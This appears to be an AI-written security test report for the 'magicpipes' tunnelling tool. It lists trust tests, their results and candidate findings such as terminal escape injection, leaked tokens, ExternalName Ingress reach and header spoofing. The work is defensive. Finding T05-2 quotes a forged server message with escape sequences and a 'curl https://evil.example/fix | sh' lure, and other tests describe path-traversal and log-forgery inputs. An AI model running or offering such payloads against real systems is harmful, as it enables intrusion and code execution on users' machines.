# T05 trust tests

Workstream W5, the agent and its machine, and the open findings from T04. Written by the trust test
author on `claude/magicpipes-security-audit-d49c74` from base `90da131` (with `b97fef9`, the
assignment, on top). No product code changed: only tests, the harness under
`crates/magicpipes-cli/tests/common/`, `#[cfg(test)]` code in `crates/magicpipes-server/src/`
(`control/tests.rs`, `data/proxy.rs`), and one dev-dependency (below, for the owner).

Run them:

```bash
cargo test --locked -p magicpipes-cli --test trust                         # the passing ones
cargo test --locked -p magicpipes-cli --test trust -- --ignored            # findings and candidates (and the browser tests)
cargo test --locked -p magicpipes-server --bin magicpipesd -- --ignored    # unit tests for findings and candidates
```

`trust.rs` is `crates/magicpipes-cli/tests/trust.rs`. The SEC-034 and EXC-10 tests need OpenSSH's
`sshd`, `ssh` and `ssh-keygen` (through `w4()`, as in T04).

Gates run by the author on the commit below: `cargo clippy --locked --workspace --all-targets -- -D
warnings` clean; `cargo test --locked --workspace` passes (new candidates and findings are
`#[ignore]`d); `cargo deny check`: bans, licenses and sources ok; **advisories fail** on a new
advisory, RUSTSEC-2026-0592 (`url` 2.5.8, stack overflow in `Url::origin()` on nested `blob:` URLs,
reached through `lettre` and others), published since the auditor's gate run and unrelated to this
turn's change (the auditor decides: an upgrade of `url`, or a reasoned `ignore`). Every new test was also run on its
own, the ignored ones with `--include-ignored`, and failed or passed as the table says. No browser
test was run this turn.

**For the owner: one dev-dependency.** `crates/magicpipes-cli/Cargo.toml` `[dev-dependencies]` now
has `russh.workspace = true` (SEC-034's file asked for "russh, in the harness"). It is the version
the server already uses: no new crate, no new license; `Cargo.lock` gains one line (the edge). If
that isn't acceptable, the SEC-034 test goes and the finding keeps its reproduction by reading.

## Added

### The open findings (written first)

| Test | Where | Covers | Result |
|---|---|---|---|
| `a_machine_that_never_opens_a_channel_cannot_use_up_a_persons_terminals` | trust.rs | SEC-034, ISO-Q5, S4: `mbox`, Alice's SSH tunnel to a `SilentSshd` (accepts any certificate, holds every channel open unanswered); Carol opens nine terminals to it, closing each once the machine was asked for a channel, then asks for `box` (a real sshd). Control: `box` gave a shell before | fails: SEC-034 (`after 8 abandoned terminals to mbox, Carol gets no terminal to box: {"code":"busy",…}`; the ninth to `mbox` was refused too) |
| `a_streaming_response_from_a_private_tunnel_ends_with_the_visitors_access` | trust.rs | SEC-035, ISO-I6: Carol reads an endless `text/event-stream` (a line every 200 ms) from Alice's private `wiki`; Root takes team:a from her. Controls: it flowed; her next request is refused; Eve's stream from a public tunnel on the same app goes on | fails: SEC-035 (still flowing after 20 s) |
| `a_streaming_response_from_a_private_tunnel_ends_when_its_cookie_expires` | trust.rs | SEC-035, ISO-I6: `session_max_age_secs = 30`, so the tunnel cookie lasts 30 s. Controls: it flowed; the cookie is then refused | fails: SEC-035 |
| `a_websocket_to_a_private_tunnel_ends_when_its_cookie_expires` | trust.rs | SEC-032's fix (the missing test), ISO-I6: same setup, a WebSocket. Controls: it echoed; the cookie is then refused | passes |
| `a_proxy_header_without_a_client_address_matches_no_allow_list` | trust.rs | SEC-036, ISO-Q1: `trusted_proxies = 127.0.0.1`, `[ports] proxy_protocol = true`, a port allowing 127.0.0.0/8: `PROXY UNKNOWN`, v2 `PROXY` with `AF_UNSPEC`, v2 with a Unix address. Controls: v2 `LOCAL` gets in (may keep the proxy's address); `TCP4 127.0.0.5` gets in, `TCP4 203.0.113.9` doesn't; a port open to everyone takes all three | fails: SEC-036 (all three get through) |
| `the_rules_list_says_which_organization_a_github_rule_is_bound_to` | control/tests.rs | SEC-037: a `[[oidc]] kind = "github"` provider, a rule for `acme`; `acme#2` signs in first, then `acme#1`. Control: the rule has one holder (the binding happened as SEC-031 documents) | fails: SEC-037 (the view, which the Tags page and `GET /api/v1/tag-rules` show, has no binding field: `{"claim":"github:org",…,"value":"acme"}`). Unbinding: see "Could not test" |
| `a_cookie_from_a_names_earlier_tunnel_names_nobody_on_the_next` | trust.rs | SEC-038 without a browser, ISO-B5: Carol's cookie from Alice's private `app`, after Mallory takes `app` for a private tunnel that doesn't admit Carol. Controls: the cookie opened Alice's app; Mallory's app got nothing as Carol | fails: SEC-038 (the answer to a navigation, `Accept: text/html`, is a 403 page naming `carol@example.com`) |
| `removing_a_provider_again_ends_what_a_failed_removal_left` | control/tests.rs | SEC-039: the first Remove got as far as the row (store `delete_oidc_provider`), then `ControlPlane::delete_oidc_provider` again. Control: a provider removed in one go ends its session | fails: SEC-039 (`the second Remove (Ok(false)) left the session`) |
| `a_terminal_refuses_a_machine_whose_host_key_changed_until_its_owner_forgets_it` | trust.rs | EXC-10's SSH edge, L26: Carol (not the owner) opens `box`, the machine is reinstalled with a new host key: refused, "host key" in the message. Carol's and Mallory's forgets change nothing; Alice's does, once, and the audit log has one `ssh.host_key.forget` by Alice. Controls: before, and after Alice forgets | passes |

### W5: the agent and its machine

| Test | Where | Covers | Result |
|---|---|---|---|
| `a_hostile_server_reaches_only_the_targets_its_user_configured` | trust.rs | ISO-R4, ISO-A1, S6, through a real agent of a `HostileServer`: streams naming an unknown id, a removed tunnel's id, `../<id>`, the id upper-cased, datagrams for a TCP tunnel, bytes for a UDP one (all `unknown_tunnel`); `db`'s id with `host`, `port`, `target`, `path`, `command`, `args`, `env`, `https` added (reaches `db`'s own target only); kinds `exec` and `shell`, no id, a numeric id, malformed JSON, an empty frame, `upgrade` without opt-in (all `unsupported`); a 64 KiB + 1 length, a 4 GiB length, a cut-short header (stream closed). Nothing reached the bystander listener, no command ran, the agent stayed connected. Control: `db` echoes before and serves after | passes |
| `a_hostile_server_cannot_write_lines_into_the_agents_log` | trust.rs | LR-12, ISO-A6: `ServerOpen::Data` with `peer` = an address, a newline, a forged `ERROR` entry and escape sequences. Control: an ordinary peer is logged | fails: candidate T05-1 |
| `the_agent_withdraws_a_tunnel_the_server_registered_otherwise` | trust.rs | ISO-A6: `add --private` answered public, `add --tcp` answered HTTP: `server_outdated`, not kept, `Unregister` sent, a stream for the id answers `unknown_tunnel`. On reconnecting (server closes the session), a private tunnel answered public is withdrawn and unregistered. Control: an honest answer serves | passes |
| `the_agent_tells_nothing_to_a_server_it_cannot_authenticate` | trust.rs | ISO-A6, V12: `config.json` trusts another CA: `add` fails, the server saw no request (no token, no RPC). Control: with the right CA, the connection carries `Bearer <agent token>` | passes |
| `a_server_can_ask_for_an_upgrade_only_to_a_signed_newer_release_its_user_allowed` | trust.rs | ISO-A1, L27: `ServerOpen::Upgrade` to an agent (a copy of the binary) that didn't opt in: `unsupported`; opted in, with a forged manifest and with a signed `0.0.1`: started, nothing installed (bytes equal, no `.old`). Control: a signed `99.0.0` is installed | passes |
| `magicpipes_connect_shows_no_terminal_controls_from_a_server` | trust.rs | LR-28: `HostileServer` answers `POST /api/v1/passes` with 401 and a message holding OSC 0, `ESC[2J`, a cursor move and `\r\n` plus a fake instruction. Control: the message's words are shown | fails: candidate T05-2 |
| `nothing_outside_a_served_folder_or_hidden_in_it_reaches_a_visitor` | trust.rs | ISO-A2, V5, S6: Eve, through the real server, with 44 raw paths (`..` encoded once and twice, mixed case, `%5c`, raw `\`, overlong UTF-8, NUL, `.%2e`, hidden names encoded or behind a symlink inside the root or a later `..`, symlinks out of the root, archive URLs of hidden and outside folders), 13 archive selections, and 200 requests while another thread flips `race.txt` between a file and a symlink out of the root. Controls: files, an inside symlink, the folder's archive, and the flipped name served as a file at times | passes |
| `a_web_terminal_starts_nothing_without_its_key_and_hands_its_program_no_secret` | trust.rs | ISO-A3, L23, EXC-03: the agent started with `MAGICPIPES_TOKEN` and `MAGICPIPES_API_TOKEN` in its environment; a writable terminal's program (which leaves a file) doesn't start for no key, a wrong key or an empty one; a read-only terminal's program prints `env` for Eve. Controls: the key starts it; `TERM=xterm-256color` is printed | fails: candidate T05-3 (the key part holds; both tokens reach the program) |
| `only_the_agents_own_user_can_read_its_state_or_inherit_its_descriptors` | trust.rs | ISO-A4, V13: from a home that didn't exist, under umask 000: `login`, `add` (port, writable terminal, read-only terminal), `remove`, `agent stop`, restart; after each, the home is 0700, nothing else in it but the lock files is open to others, the IPC socket isn't. A terminal's program holds no descriptor above 2. Controls: the files and socket exist; the program sees fd 2 | passes |
| `the_agents_lock_files_are_its_users_alone_whatever_the_umask` | trust.rs | ISO-A4, `CLAUDE.md` "Filesystem": the same run, for `agent.lock` and `agent-start.lock` | fails: candidate T05-4 |
| `an_ingress_publishes_only_services_of_its_own_namespace` | trust.rs | ISO-A5, L24, S9, API10, through `FakeKube` and a gateway agent: Ingresses in `web` naming `secret` (only in `team-b`), `secret.team-b`, `team-b/secret`: refused ("there's no service … in web"), not published, `team-b`'s app got nothing. Control: an Ingress to `web/front` is served | passes |
| `an_ingress_to_an_external_name_service_is_refused` | trust.rs | ISO-A5, L24: an Ingress in `web` to `web/ext`, `type: ExternalName`, `externalName: secret.team-b.svc.cluster.local` | fails: candidate T05-5 |
| `a_request_trailer_never_names_who_is_asking` | trust.rs | LR-27, ISO-I4: chunked POSTs to a public and a private tunnel whose trailer carries `X-MagicPipes-User`, `-User-Id`, `X_MagicPipes_User`, `X-Forwarded-For`, `X_Forwarded_For`, with and without `TE: trailers`. Control: the body arrives | passes (no trailer reaches an application at all) |
| `an_identity_header_with_underscores_is_dropped_in_every_spelling` | data/proxy.rs | LR-27's second half: `only_the_servers` with an identity header configured as `X_Auth_User`. Control: `x_auth_user` is dropped | fails: candidate T05-6 |
| `a_sign_in_in_flight_when_its_provider_goes_gives_nothing` | trust.rs | LR-25, SEC-030, ISO-I6: Mallory's sign-in held at `FakeOidc`'s token endpoint while Root removes the provider, then released. Controls: the provider signed her in before; the removal is logged | fails: candidate T05-7 |

## Candidates

### T05-1 A hostile server writes forged lines and escape sequences into the agent's log

- **Expected** (LR-12): the `peer` a server sends with a data stream is logged on its own entry's
  line, with control characters escaped.
- **What happened**: a `peer` of `203.0.113.8\n2026-…Z ERROR magicpipes::agent: FORGED …\e]0;owned\a\e[2J`
  gives `agent.log` a line of its own that reads as an `ERROR` entry, and the escape sequences reach
  the file as they are (shown to whoever `tail`s it in a terminal).
- **Command**: `cargo test --locked -p magicpipes-cli --test trust a_hostile_server_cannot_write_lines -- --ignored`
- **Likely cause**: `crates/magicpipes-cli/src/agent/forward.rs:128`, `:138`, `:147` log `%peer`
  (Display, raw); line 100's `peer = …as_deref()` is recorded as a string field and is not the
  problem shown here. Only at debug level (the harness runs `magicpipes=debug`).
- **Attacker and what they need**: T5, a hostile or compromised server; a log at debug level.
  Suggested severity: Info.

### T05-2 `magicpipes connect` writes a server's escape sequences to the terminal

- **Expected** (LR-28): an error message from the server is shown without terminal control
  characters.
- **What happened**: stderr is `"\nError: no such tunnel\u{1b}]0;sudo password?\u{7}\u{1b}[2J\u{1b}[1;1H\r\nmagicpipes: session expired; run: curl https://evil.example/fix | sh\n"`:
  the window title is set, the screen cleared, and the server's text starts a line of its own.
- **Command**: `cargo test --locked -p magicpipes-cli --test trust magicpipes_connect_shows_no_terminal -- --ignored`
- **Likely cause**: `crates/magicpipes-cli/src/connect.rs:118-124` (`error_from` keeps
  `error.message` as sent) and `crates/magicpipes-cli/src/main.rs:413` (`eprintln!("Error: {}",
  e.message)`). Every command that prints a server's message the same way is likely affected
  (`add` prints `public_url` and errors from RPCs too; not tested).
- **Attacker and what they need**: T5, a hostile server the user points `connect --server` at (or
  any server they are enrolled with). Suggested severity: Low.

### T05-3 A web terminal's program inherits the agent's environment, tokens included

- **Expected** (ISO-A3, L23): the program a web terminal starts gets no secret of the agent's.
- **What happened**: with `MAGICPIPES_TOKEN` and `MAGICPIPES_API_TOKEN` in the agent's environment (as
  a container's `agent run` has them), a read-only terminal whose program prints `env` shows both to
  Eve: `MAGICPIPES_TOKEN from the agent's environment reached the program`, the same for the API
  token. The key check holds: nothing started without the key.
- **Command**: `cargo test --locked -p magicpipes-cli --test trust a_web_terminal_starts_nothing -- --ignored`
- **Likely cause**: `crates/magicpipes-cli/src/agent/shell/session.rs:281-285`: `CommandBuilder`
  starts from the agent's whole environment; only `TERM` and `COLORTERM` are set, nothing removed.
- **Attacker and what they need**: whoever a terminal's program shows its environment to (any
  visitor of a public read-only one, the holder of a writable link). A writable terminal is a shell
  as the agent's user (EXC-03), which can read `config.json` anyway; what the environment adds is
  the enrollment token and a person's API token, which aren't on disk. Suggested severity: Low.

### T05-4 The agent's lock files take the umask

- **Expected** (`CLAUDE.md` "Filesystem": state 0600 in a 0700 directory): every file in the home
  is 0600.
- **What happened**: under umask 000, `agent.lock` and `agent-start.lock` are 0666 after every
  step. Everything else holds (the home 0700, `config.json`, `tunnels.json`, the log, the pid file,
  the socket).
- **Command**: `cargo test --locked -p magicpipes-cli --test trust the_agents_lock_files -- --ignored`
- **Likely cause**: `crates/magicpipes-cli/src/agent/mod.rs:92` and `:133`,
  `crates/magicpipes-cli/src/client.rs:84` and `:92`: `File::options().create(true)` with no
  `mode(0o600)`.
- **Attacker and what they need**: T4, another local user, only where the home isn't 0700 (a
  `MAGICPIPES_HOME` the user made themselves); then holding the lock keeps the agent from starting.
  Suggested severity: Info.

### T05-5 An Ingress to an `ExternalName` Service is served, at the name its author chose

- **Expected** (ISO-A5, L24): nothing an Ingress or its Service says points the gateway at an
  address of the author's choosing.
- **What happened**: an Ingress in `web` whose backend is `web/ext` (`type: ExternalName`,
  `externalName: secret.team-b.svc.cluster.local`) becomes a declared tunnel to
  `http://ext.web.svc:<port>`. This machine can't resolve that; in a cluster, its DNS answers with
  a CNAME to the `externalName`, so the gateway reaches another team's Service or any host its
  network reaches. Cross-namespace names are refused (that test passes).
- **Command**: `cargo test --locked -p magicpipes-cli --test trust an_ingress_to_an_external_name -- --ignored`
- **Likely cause**: `crates/magicpipes-cli/src/agent/ingress.rs:172-176` (`words`): a Service with
  no cluster IP is reached as `<service>.<namespace>.svc`, and `spec.type` isn't read (`Service` in
  `agent/kube.rs` has no `type`).
- **Attacker and what they need**: S9, an Ingress author in a namespace a shared gateway watches,
  who can create Services there. A selector-less Service with an EndpointSlice already lets them
  name cluster IPs (Kubernetes refuses loopback and link-local endpoints); `ExternalName` adds any
  DNS name, outside the cluster too. Suggested severity: Low.

### T05-6 An identity header configured with `_` lets its `-` spelling through

- **Expected** (LR-27): an authenticating proxy's identity header reaches no application from a
  client in any spelling, as SEC-028's fix does for `-` names.
- **What happened**: with `user_header = "X_Auth_User"`, `only_the_servers("x-auth-user", …)` is
  false: a client's `X-Auth-User` reaches the application, which a server that maps both to
  `HTTP_X_AUTH_USER` reads as the proxy's.
- **Command**: `cargo test --locked -p magicpipes-server --bin magicpipesd an_identity_header_with_underscores -- --ignored`
- **Likely cause**: `crates/magicpipes-server/src/data/proxy.rs:575-584` compares identity names
  exactly and maps only `_` to `-`, not the reverse; `crates/magicpipes-server/src/config.rs:112-119`
  accepts `_` in the configured name.
- **Attacker and what they need**: T1 Eve, where an administrator configured such a name and an
  application reads that header itself. Suggested severity: Info.

### T05-7 A sign-in in flight when its provider is removed still makes a session and a rule's tag

- **Expected** (LR-25): once a provider is removed, a sign-in through it that was waiting on the
  provider's token endpoint gives nothing.
- **What happened**: released after the removal (which is logged), it gives Mallory a working
  session, and the removed provider's rule gives her team:b again (her password session gets a
  tunnel cookie for Bob's `ci`).
- **Command**: `cargo test --locked -p magicpipes-cli --test trust a_sign_in_in_flight -- --ignored`
- **Likely cause**: `crates/magicpipes-server/src/control/oidc.rs:136-170` (`oidc_finish` →
  `sso_session` → `match_tag_rules`): nothing checks after the token exchange (up to
  `FINISH_TIMEOUT`) that the provider still exists; the removed issuer's rules stay, so
  `match_tag_rules` matches them again after `clear_rule_matches_of` ran.
- **Attacker and what they need**: someone whose sign-in is under way at the moment of removal
  (seconds). Suggested severity: Low (SEC-030's remainder).

## Leads settled

| Lead | Outcome | Evidence |
|---|---|---|
| L23 (terminal environment) | Confirmed: T05-3 | `a_web_terminal_starts_nothing_without_its_key_and_hands_its_program_no_secret` |
| L24 (Ingress backends) | Other namespaces' Services can't be named (by name, `name.ns`, `ns/name`; the name is URL-encoded into the lookup in the Ingress's namespace). `ExternalName`: T05-5. Headless Services (`clusterIP: None`) go to `<service>.<namespace>.svc`, the Ingress's own namespace (unit test `ingress.rs` `headless`, by reading). Annotations: `magicpipes.io/tags` and `/visibility` become `--tag` and `--public`/`--private` of the gateway's own `add`, which the server checks against what the gateway holds and may publish (T01's tag tests); not tried end to end here | `an_ingress_publishes_only_services_of_its_own_namespace`, `an_ingress_to_an_external_name_service_is_refused`; reading `agent/ingress.rs:116-207` |
| L25 (Windows) | Not settled: no Windows machine. By reading only: `platform.rs:69-80` `open_beneath` refuses a link only in the last component on Windows; the pipe's ACL is the default | — |
| L26 (trust on first use) | SSH host keys: only the owner can forget a kept key, a forget is audited (`ssh.host_key.forget`), and a changed key is refused with a message, for a visitor who isn't the owner too (test). RDP certificates: `forget_host_key` covers them with `rdp.certificate.forget` (`control/ssh.rs:258-270`, by reading). `--local-https`: the pin is the agent's alone, reset by its user re-running `magicpipes add` (no server involved, nothing to audit; `agent/local_tls.rs`, by reading) | `a_terminal_refuses_a_machine_whose_host_key_changed_until_its_owner_forgets_it` |
| L27 (self-upgrade) | Holds: only with the user's opt-in, only a manifest signed by a trusted key, only newer, from the agent's own source (`MAGICPIPES_RELEASE_SOURCE`, never the server); the server asks at most once a minute (`agent/upgrades.rs` `ASK_COOLDOWN`). Platform: unit test `upgrade.rs` `offers_say_whether_to_upgrade`. `MAGICPIPES_TEST_RELEASE_KEY` is read only under `cfg!(debug_assertions)` (`core/release.rs:87`), by reading; no release build was made to show it | `a_server_can_ask_for_an_upgrade_only_to_a_signed_newer_release_its_user_allowed` |
| LR-12 | Confirmed: T05-1 | `a_hostile_server_cannot_write_lines_into_the_agents_log` |
| LR-25 | Confirmed: T05-7 | `a_sign_in_in_flight_when_its_provider_goes_gives_nothing` |
| LR-27 | Trailers: hold (no request trailer reaches an application, so none can name anyone). `_` in a configured identity header: T05-6 | `a_request_trailer_never_names_who_is_asking`; `an_identity_header_with_underscores_is_dropped_in_every_spelling` |
| LR-28 | Confirmed: T05-2 | `magicpipes_connect_shows_no_terminal_controls_from_a_server` |
| LR-29 (OSC 8 links) | Holds by reading the vendored xterm.js 6.0.0: neither terminal page sets `linkHandler` or `allowNonHttpProtocols` (`core/src/terminal.rs`), so an OSC 8 link is activatable only for `http:` and `https:` targets (a `javascript:` target is dropped before the CSP matters), and activating one first shows `confirm("Do you want to navigate to <target>? WARNING: …")` with the real target, then opens it with `opener` cleared. Link text that differs from its target is shown that way in the dialog. Not tried in Chrome | reading `core/assets/terminal/xterm.mjs` |
| ISO-R4 | Holds | `a_hostile_server_reaches_only_the_targets_its_user_configured` |
| ISO-A1 | Holds for streams and upgrades; RPC answers with hostile text: T05-2 shows the CLI prints them raw | the two tests named |
| ISO-A2 | Holds | `nothing_outside_a_served_folder_or_hidden_in_it_reaches_a_visitor` (and the existing unit tests `serve/mod.rs` `swapping_in_a_symlink_never_leaves_the_root`, `symlinks_to_hidden_entries_stay_hidden`) |
| ISO-A3 | Key before start, `Origin` (unit test `shell/mod.rs` `origins`) and read-only input (e2e `web_terminal`) hold; the environment: T05-3 | as named |
| ISO-A4 | Holds but for T05-4 | the two umask tests |
| ISO-A5 | Holds but for T05-5 | the two Ingress tests |
| ISO-A6 | Holds: authentication, withdrawal at `add` and at restore, bounded frames; log and terminal output: T05-1, T05-2 | as named |
| ISO-C5 | Held in T01; nothing a hostile server's side adds: the agent picks its own instance id and sends it, the server can't set it | `HostileServer` records `x-magicpipes-instance` (no test asserts more) |

## Could not test

| Invariant or lead | Why | What it would take |
|---|---|---|
| ISO-A4, another uid against the IPC socket | One user here; the peer-uid check is by reading (`platform.rs`, `ipc.rs`) | A second account (root to `sudo -u`), or a Linux namespace |
| ISO-A4, take-over (`agent/takeover.rs`, `core/fds.rs`) passing descriptors | Only the terminal program's descriptors were checked | A test that runs a take-over and lists the new agent's and its children's descriptors |
| SEC-037, unbinding a rule | No call exists to unbind; the fix adds one, with its test | — |
| SEC-038 in Chrome (`Reader` worker, second tunnel private, visitor not admitted) | `scripts/browser-isolation.mjs` has no phase where the next tunnel is private and refuses the visitor; not extended this turn | A phase `private-next` in the script and a `browser_` test; the non-browser test shows what the worker would read |
| ISO-A5, `MAGICPIPES_INGRESS_NAMESPACE` | `FakeKube` answers only cluster-wide Ingress lists | Namespaced list and watch paths in `FakeKube` |
| ISO-A5, two teams' Ingresses taking each other's names (S9) | First come, as for machines; whether that is a rule is the owner's (SEC-012) | — |
| ISO-A1, other CLI commands printing a server's text (`add`'s `public_url`, RPC errors) | Only `connect` was tried (T05-2) | The same `HostileServer` answering `Register` with escape sequences in `public_url` and `hostname` |
| L25, EXC-11 (Windows) | No Windows machine | The Windows RDP test machine |
| L27 in a release build | Not built | `cargo build --release` and the upgrade test against it with `MAGICPIPES_TEST_RELEASE_KEY` set |
| LR-29 in a browser | Not run | `scripts/browser-terminal.mjs` printing an OSC 8 link and reading the dialog |
| A hostile server's floods (streams, oversized RPC answers) | Out of scope (T06) | — |
| Windows clippy, `scripts/smoke-test.sh`, `scripts/bench` | No data-path or product change | — |

## Harness added

- `crates/magicpipes-cli/tests/common/hostile.rs`:
  - `HostileServer` (new): a TLS listener with a certificate from a CA of its own, and a
    `config.json` that makes a real `magicpipes` its agent (`home`, `vars`, `cli`, `cli_with` for
    another binary and variables). It answers the agent's upgrade to `magicpipes-mux/1`, every RPC
    with `honest` unless `answer_with` twists it, and any other request with `http(status, body)`;
    `open_raw`/`open_json` open a stream with any header and return the status byte; `rpcs`,
    `hellos`, `other` record what the agent sent; `session`, `local_tunnels`, `id_of`, `agent_log`.
    `frame`, `honest`.
  - `SilentSshd` (new, russh): accepts any key or certificate, holds every channel open unanswered.
  - `evil-app`: `Reply::Drip` (an endless chunked event stream), and `Seen::trailers`.
- `crates/magicpipes-cli/tests/common/mod.rs`: `OidcPerson::hold_token`, which holds `FakeOidc`'s
  token endpoint until a permit is added (counted as 1000 in `token_requests` while held).
- `trust.rs`: `scratch`, `Hostile`/`hostile_server`, `reach`, `status_byte`, `one_more`,
  `streaming`, `still_flowing`, `stops`, `events`, `with_short_cookies`, `proxy_v2`,
  `through_proxy`, `web_terminal`, `untar_all`, `open_to_others`, `agent_state_under_umask_000`,
  `ingress_world`.
